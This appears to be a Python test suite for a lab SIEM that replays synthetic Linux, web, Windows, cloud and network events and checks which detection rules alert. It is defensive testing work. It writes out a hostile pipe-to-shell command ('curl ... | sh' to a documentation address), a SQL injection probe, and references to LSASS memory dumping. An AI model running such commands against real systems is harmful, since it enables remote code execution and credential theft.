"""Synthetic events of each source: stored in ECS, then the exact alerts.

Cumulative risk alerts depend on everything a host, a user or an address did
before, so they are left out of the exact counts here. S-03 checks them.
"""

import json
import pathlib
import unittest
from collections import Counter
from datetime import datetime, timedelta, timezone

from siem import admin, new_alerts, replay, sample, streams, syslog, wait_until

BRUTEFORCE = "16a133d2-dbfa-4fbf-bed4-6822d1da1862"
THEN_SUCCESS = "1339f97e-c78f-4dc3-a3c4-dc7795912826"
PORT_SCAN = "179263d3-1e0e-42fd-8b00-b1e5fbe5a7dc"
RISK = "5b1d0f4e-7c2a-4e8b-9a61-52b3a0e1c0de"
PIPE_TO_SHELL = "5c9385ea-b88d-4260-afdd-2afdec343b00"
SHADOW_FILE = "9060082f-6da6-4a74-bc7e-3bb0159414c7"
CLOUDTRAIL = "1e481e1b-8c3b-4035-ac92-c6124edb1960"
INBOX_RULE = "bd6d8f0e-bfed-401a-a671-6f3e4def0ed4"
ENCODED_POWERSHELL = "d9bda2c7-65d6-450d-bc1e-fa51f534e1cd"
ACCOUNT_CREATED = "a83a0cc5-67ad-44b7-951d-be1dc47eef7d"
INTEL_LOGIN = "80cf12ac-0f4c-4610-87cf-c11ada5921b7"
INTEL_OUTBOUND = "cc4fcb0f-5d65-4937-a3b6-f492eb2141f8"
LSASS_DUMP = "fe4d9e4c-c563-451c-82fe-4bd8032cb996"
WEB_SCANNER = "07f5542d-0824-48a7-aeae-2cf53cb0c4cf"
IDS_SCAN = "83ed8759-ba39-4722-906b-866a4d4055bc"
KNOWN_BAD = "203.0.113.77"  # in the local indicator file


def search(index, query, size=0, **more):
    status, body = admin("POST", f"{index}/_search", {"size": size, "query": query, **more})
    assert status == 200, body
    return body


def by_rule(alerts):
    return Counter(a["rule"]["id"] for a in alerts if a["rule"]["id"] != RISK)


def one(alerts, rule):
    (alert,) = [a for a in alerts if a["rule"]["id"] == rule]
    return alert


class Linux(unittest.TestCase):
    def test_system_and_audit_records(self):
        host, address = "it-linux-01", "192.0.2.40"
        now = datetime.now(timezone.utc)
        sudo = "alice : TTY=pts/1 ; PWD=/home/alice ; USER=root ; COMMAND="
        lines = [(host, "sshd", f"Failed password for alice from {address} port 5000{i} ssh2") for i in range(3)]
        lines += [
            (host, "sshd", f"Invalid user oracle from {address} port 50004"),
            (host, "sshd", f"Accepted password for alice from {address} port 50005 ssh2"),
            (host, "sudo", sudo + "/usr/bin/id"),
            (host, "sudo", sudo + "/usr/sbin/useradd -m labtest"),
            (host, "useradd", "new user: name=labtest, UID=1002, GID=1002, home=/home/labtest, shell=/bin/sh, from=none"),
            (host, "sudo", sudo + "/usr/sbin/userdel -r labtest"),
            (host, "userdel", "delete user 'labtest'"),
        ]
        # Audit records of the lab: several lines form one event. victim-linux is the only host the playbooks know.
        audit = []
        for line in pathlib.Path("/auditd/sample.log").read_text(encoding="utf-8").splitlines():
            if line and not line.startswith("#"):
                group, record = line.split("|", 1)
                when = f"{now.timestamp():.3f}"
                audit.append(("victim-linux", "audit-log", record.replace("@TS@", when).replace("@SEQ@", str(7000 + int(group)))))
        alerts = new_alerts(lambda: syslog([(*line, now) for line in lines + audit]), 17)

        def actions():
            body = search("siem-events-*", {"bool": {"filter": [{"terms": {"host.name": [host, "victim-linux"]}}, {"terms": {"event.module": ["system", "auditd"]}}]}}, aggs={"a": {"terms": {"field": "event.action", "size": 50}}})
            return {bucket["key"]: bucket["doc_count"] for bucket in body["aggregations"]["a"]["buckets"]}

        expected = {
            "ssh_login": 4, "ssh_invalid_user": 1, "sudo_command": 3, "user_created": 1, "user_deleted": 1,
            "executed": 3, "authenticated": 1, "logged-in": 1, "ran-command": 1, "added-user-account": 1,
        }
        wait_until("17 stored events", lambda: sum(actions().values()) == 17)
        self.assertEqual(actions(), expected)

        # Few failures and a login do not alert. The two audit commands do.
        self.assertEqual(by_rule(alerts), {PIPE_TO_SHELL: 1, SHADOW_FILE: 1})
        alert = one(alerts, PIPE_TO_SHELL)
        self.assertEqual((alert["event"]["kind"], alert["siem"]["level"]), ("alert", "high"))
        self.assertIn("T1059.004", alert["threat"]["technique"]["subtechnique"]["id"])

        # The hexadecimal argument of the kernel is decoded
        body = search("siem-events-auditd-*", {"wildcard": {"process.command_line": "*curl -s http://198.51.100.23*"}}, 5)
        found = [(h["_source"]["process"]["command_line"], h["_source"]["process"]["working_directory"]) for h in body["hits"]["hits"]]
        self.assertEqual(found, [("bash -c curl -s http://198.51.100.23/x.sh | sh", "/tmp")])

        # The address type accepts a network
        body = search("siem-events-system-*", {"bool": {"filter": [{"term": {"host.name": host}}, {"term": {"source.ip": "192.0.2.0/24"}}]}})
        self.assertEqual(body["hits"]["total"]["value"], 5)

    def test_web_requests(self):
        browser, scanner = "Mozilla/5.0 (X11; Linux x86_64) Firefox/133.0", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"
        requests = [("/", 200, browser), ("/admin/", 403, "curl/8.14.1"), ("/", 200, scanner), ("/?id=1%27", 200, "sqlmap/1.8.2#stable (https://sqlmap.org)")]
        now = datetime.now(timezone.utc)
        lines = []
        for i, (uri, status, agent) in enumerate(requests):
            # Same fields as the log format of lab/nginx/nginx.conf
            entry = {
                "time": now.isoformat(timespec="seconds"), "server_name": "it-web-01", "remote_addr": "192.0.2.80", "remote_port": str(41000 + i),
                "method": "GET", "uri": uri, "path": uri.split("?")[0], "query": uri.partition("?")[2], "protocol": "HTTP/1.1", "status": status,
                "bytes": 100, "referer": "", "user_agent": agent, "request_time": 0.001, "host": "it-web-01", "server_port": "80",
            }
            lines.append(("it-web-01", "nginx", json.dumps(entry), now))
        alerts = new_alerts(lambda: syslog(lines), 4)
        # Neither the browser nor the refused page alerts
        self.assertEqual(by_rule(alerts), {WEB_SCANNER: 2})
        found = {a["siem"]["source_event"]["user_agent"]["original"].split("/")[0] for a in alerts if a["rule"]["id"] == WEB_SCANNER}
        self.assertEqual(found, {"Mozilla", "sqlmap"})


class Replayed(unittest.TestCase):
    """The same known bad address attacks Windows, AWS and Microsoft 365, in this order."""

    def test_1_windows(self):
        events = sample("windows/logon_bruteforce.json")
        alerts = new_alerts(lambda: replay("windows", events), 7)
        self.assertEqual(by_rule(alerts), {BRUTEFORCE: 1, THEN_SUCCESS: 1, INTEL_LOGIN: 1})
        success = one(alerts, THEN_SUCCESS)
        self.assertEqual(success["siem"]["correlation"]["group"], {"source.ip": KNOWN_BAD})
        # High level, correlation, known bad address and critical asset
        self.assertEqual(success["event"]["risk_score"], 100)
        self.assertGreaterEqual(len(success["siem"]["risk_factors"]), 3)
        indicator = one(alerts, INTEL_LOGIN)["threat"]["enrichments"][0]
        self.assertEqual((indicator["indicator"]["ip"], indicator["matched"]["field"]), (KNOWN_BAD, "source.ip"))

    def test_2_powershell_and_account(self):
        events = sample("windows/powershell_encoded.json") + sample("windows/ad_account_created.json")
        alerts = new_alerts(lambda: replay("windows", events), 6)
        self.assertEqual(by_rule(alerts), {ENCODED_POWERSHELL: 1, INTEL_OUTBOUND: 1, ACCOUNT_CREATED: 1})

    def test_3_cloudtrail(self):
        events = sample("cloudtrail/disable_logging.json")
        alerts = new_alerts(lambda: replay("cloudtrail", events), len(events))
        self.assertEqual(by_rule(alerts), {CLOUDTRAIL: 2, INTEL_LOGIN: 1})
        self.assertEqual(one(alerts, INTEL_LOGIN)["siem"]["source_event"]["event"]["module"], "aws")
        for threat in (a["threat"] for a in alerts if a["rule"]["id"] == CLOUDTRAIL):
            self.assertIn("Disable or Modify Cloud Log", threat["technique"]["subtechnique"]["name"])
            self.assertIn("Defense Impairment", threat["tactic"]["name"])

    def test_4_microsoft_365(self):
        events = sample("m365/inbox_forwarding.json")
        alerts = new_alerts(lambda: replay("m365", events), len(events))
        # The second inbox rule of the sample is legitimate
        self.assertEqual(by_rule(alerts), {INBOX_RULE: 1, INTEL_LOGIN: 1})
        self.assertEqual(one(alerts, INTEL_LOGIN)["siem"]["source_event"]["event"]["module"], "o365")

    def test_5_lsass_dump(self):
        alerts = new_alerts(lambda: replay("windows", sample("windows/lsass_dump.json")), 2)
        # The second rundll32 command is ordinary
        self.assertEqual(by_rule(alerts), {LSASS_DUMP: 1})
        self.assertIn("MiniDump", one(alerts, LSASS_DUMP)["siem"]["source_event"]["process"]["command_line"])


class Network(unittest.TestCase):
    """Vector reads the log files of the lab firewall and of Suricata. Neither is started."""

    def test_intrusion_detection(self):
        now = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f+0000")
        flow = {"timestamp": now, "host": "victim-linux", "in_iface": "eth0", "src_ip": "192.0.2.62", "src_port": 42000, "dest_ip": "192.0.2.61", "dest_port": 80, "proto": "TCP"}
        lines = [
            {"timestamp": now, "event_type": "stats", "stats": {"uptime": 1}},  # dropped by Vector
            {**flow, "event_type": "flow", "flow": {"bytes_toserver": 60, "bytes_toclient": 40, "pkts_toserver": 1, "pkts_toclient": 1, "state": "closed", "reason": "timeout"}},
            {**flow, "event_type": "alert", "alert": {"action": "allowed", "signature_id": 2009358, "signature": "ET SCAN Nmap Scripting Engine User-Agent Detected (Nmap Scripting Engine)", "category": "Web Application Attack", "severity": 1}},
        ]
        text = "".join(json.dumps(line) + "\n" for line in lines)
        alerts = new_alerts(lambda: pathlib.Path("/logs/suricata/eve.json").write_text(text, encoding="utf-8"), 2)
        self.assertEqual(by_rule(alerts), {IDS_SCAN: 1})
        self.assertEqual(one(alerts, IDS_SCAN)["siem"]["source_event"]["rule"]["id"], "2009358")

    def test_port_scan(self):
        alerts = new_alerts(lambda: pathlib.Path("/logs/firewall/it.json").write_text(self.lines(), encoding="utf-8"), 25)
        self.assertEqual(by_rule(alerts), {PORT_SCAN: 1})
        correlation = one(alerts, PORT_SCAN)["siem"]["correlation"]
        self.assertEqual((correlation["group"], correlation["value"]), ({"source.ip": "192.0.2.60"}, 20))

    @staticmethod
    def lines():
        now = datetime.now(timezone.utc)
        return "".join(
            json.dumps({
                "timestamp": f"{now + timedelta(milliseconds=10 * i):%Y-%m-%dT%H:%M:%S.%f}", "oob.prefix": "FW-DROP", "oob.family": 2, "oob.in": "eth0",
                "ip.protocol": 6, "src_ip": "192.0.2.60", "dest_ip": "192.0.2.61", "src_port": 40000, "dest_port": 1 + i,
            }) + "\n"
            for i in range(25)
        )


class Summary(unittest.TestCase):
    def test_base_rules_never_alert_alone(self):
        silent = [
            "af77814d-d2b8-447a-a0e5-864ab4050b9f", "13045359-d60b-496b-878e-67b26dcf90b0",
            "5d968166-47d4-41d5-95fa-d512d50a3377", "619aa7d2-1ed9-4e1a-be2a-b921f0b260cc",
        ]
        self.assertEqual(search("siem-alerts-*", {"terms": {"rule.id": silent}})["hits"]["total"]["value"], 0)

    def test_one_subject_per_source(self):
        def stored():
            body = search("siem-events-*", {"match_all": {}}, aggs={"m": {"terms": {"field": "event.module", "size": 20}}})
            return {b["key"]: b["doc_count"] for b in body["aggregations"]["m"]["buckets"]}

        total = streams()["EVENTS"]["state"]["messages"]
        wait_until(f"{total} stored events", lambda: sum(stored().values()) == total)
        self.assertEqual(set(stored()), {"system", "auditd", "windows", "aws", "o365", "firewall", "nginx", "suricata"})

    def test_alert_ids_are_unique(self):
        body = search("siem-alerts-*", {"match_all": {}}, aggs={"d": {"terms": {"field": "event.id", "min_doc_count": 2}}})
        self.assertEqual(body["aggregations"]["d"]["buckets"], [])
